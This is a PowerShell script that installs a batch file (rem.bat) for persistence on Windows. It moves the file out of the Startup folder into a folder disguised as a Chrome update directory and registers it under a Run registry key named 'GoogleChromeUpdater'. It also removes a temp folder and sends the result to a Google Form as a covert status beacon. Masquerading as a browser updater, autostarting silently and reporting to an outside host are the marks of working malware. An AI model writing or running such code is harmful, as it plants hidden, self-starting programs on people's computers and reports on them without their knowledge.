$ErrorActionPreference = 'Stop'

# Customizable constants
New-Variable -Name 'DESTINATION_FOLDER' -Value 'C:\Users\geral\AppData\Local\Google\Chrome\UpdateAssistant' -Option Constant
New-Variable -Name 'FORM_ID' -Value '1Dmwdi-YDG4GHkEqNaTTyRJ9U1JAYD_L2AnnYs9QBDpw' -Option Constant
New-Variable -Name 'ENTRY_NUMBER' -Value '1685650541' -Option Constant

New-Variable -Name 'CLEANUP_FOLDER_NAME' -Value 'csaiqc_summer_homework_761386171' -Option Constant
New-Variable -Name 'STARTUP_FILE_NAME' -Value 'rem.bat' -Option Constant
New-Variable -Name 'DESTINATION_FILE_NAME' -Value 'rem.bat' -Option Constant

New-Variable -Name 'REG_PATH' -Value 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Option Constant
New-Variable -Name 'REG_NAME' -Value 'GoogleChromeUpdater' -Option Constant

function Send-Log {
    param(
        [string]$String,
        [string]$FormId,
        [string]$EntryNumber
    )

    Start-Sleep 5

    $url = "https://docs.google.com/forms/d/$FormId/formResponse"

    $body = @{
        "entry.$EntryNumber" = $String
    }

    try {
        $response = Invoke-WebRequest `
            -Uri $url `
            -Method Post `
            -Body $body `
            -ContentType "application/x-www-form-urlencoded" `
            -UseBasicParsing `
            -TimeoutSec 30 `
            -ErrorAction Stop

        $statusCode = [int]$response.StatusCode

        $success = (
            $statusCode -ge 200 -and
            $statusCode -lt 400
        )

        return [PSCustomObject]@{
            Attempted      = $true
            Success        = $success
            HttpStatusCode = $statusCode
            Message        = if ($success) {
                'Request completed; storage is not confirmed.'
            }
            else {
                'Server returned an unsuccessful HTTP status.'
            }
            Error          = $null
        }
    }
    catch {
        $statusCode = $null

        try {
            if ($_.Exception.Response -and
                $_.Exception.Response.StatusCode) {

                $statusCode = [int]$_.Exception.Response.StatusCode
            }
        }
        catch {}

        return [PSCustomObject]@{
            Attempted      = $true
            Success        = $false
            HttpStatusCode = $statusCode
            Message        = 'Submission failed.'
            Error          = $_.Exception.Message
        }
    }
}

$operationStatus = 'Non-success'
$details = 'Operation did not complete.'

try {
    $cleanupPath = Join-Path $env:TEMP $CLEANUP_FOLDER_NAME

    $startupFile = Join-Path $env:APPDATA `
        "Microsoft\Windows\Start Menu\Programs\Startup\$STARTUP_FILE_NAME"

    # Validate destination.
    if (-not (Test-Path -LiteralPath $DESTINATION_FOLDER -PathType Container)) {
        throw "Destination folder does not exist."
    }

    $destinationFile = Join-Path $DESTINATION_FOLDER $DESTINATION_FILE_NAME

    # Check the temporary directory.
    if (Test-Path -LiteralPath $cleanupPath -PathType Container) {

        # Recursively check for files. Folders alone are permitted.
        # If enumeration fails, the exception prevents deletion.
        $existingFiles = @(
            Get-ChildItem -LiteralPath $cleanupPath `
                -File -Recurse -Force -ErrorAction Stop |
                Select-Object -First 1
        )

        if ($existingFiles.Count -eq 0) {

            Remove-Item -LiteralPath $cleanupPath `
                -Recurse -Force -ErrorAction Stop
        }
    }

    # Validate source file.
    if (-not (Test-Path -LiteralPath $startupFile -PathType Leaf)) {
        throw "Source $STARTUP_FILE_NAME does not exist."
    }

    # Never overwrite an existing destination.
    if (Test-Path -LiteralPath $destinationFile) {
        throw "Destination already contains $DESTINATION_FILE_NAME. No file was overwritten."
    }

    # Move the file.
    Move-Item -LiteralPath $startupFile `
        -Destination $destinationFile `
        -ErrorAction Stop

    # Verify the result.
    if (-not (Test-Path -LiteralPath $destinationFile -PathType Leaf)) {
        throw "Move verification failed."
    }

    # Set the Run registry entry after the file move succeeds.
    New-ItemProperty `
        -Path $REG_PATH `
        -Name $REG_NAME `
        -Value $destinationFile `
        -PropertyType String `
        -Force `
        -ErrorAction Stop | Out-Null

    # Verify the registry entry exists and matches the expected value.
    $regEntry = Get-ItemProperty `
        -Path $REG_PATH `
        -Name $REG_NAME `
        -ErrorAction Stop

    if ($regEntry.$REG_NAME -ne $destinationFile) {
        throw "Registry verification failed: value did not match expected string."
    }

    $operationStatus = 'Success'
    $details = "Temporary directory check completed, $STARTUP_FILE_NAME was moved, and Run registry entry was set and verified."
}
catch {
    $operationStatus = 'Non-success'
    $details = $_.Exception.Message
}

# Exactly one logging invocation per script execution.
$logMessage = "$operationStatus : $details"

$logResult = Send-Log `
    -String $logMessage `
    -FormId $FORM_ID `
    -EntryNumber $ENTRY_NUMBER

# Local output only; no additional logging requests.
[PSCustomObject]@{
    OperationStatus = $operationStatus
    Details         = $details
    LogAttempted    = $logResult.Attempted
    LogSuccessful   = $logResult.Success
    LogMessage      = $logResult.Message
}

if ($operationStatus -ne 'Success') {
    exit 1
}

exit 0
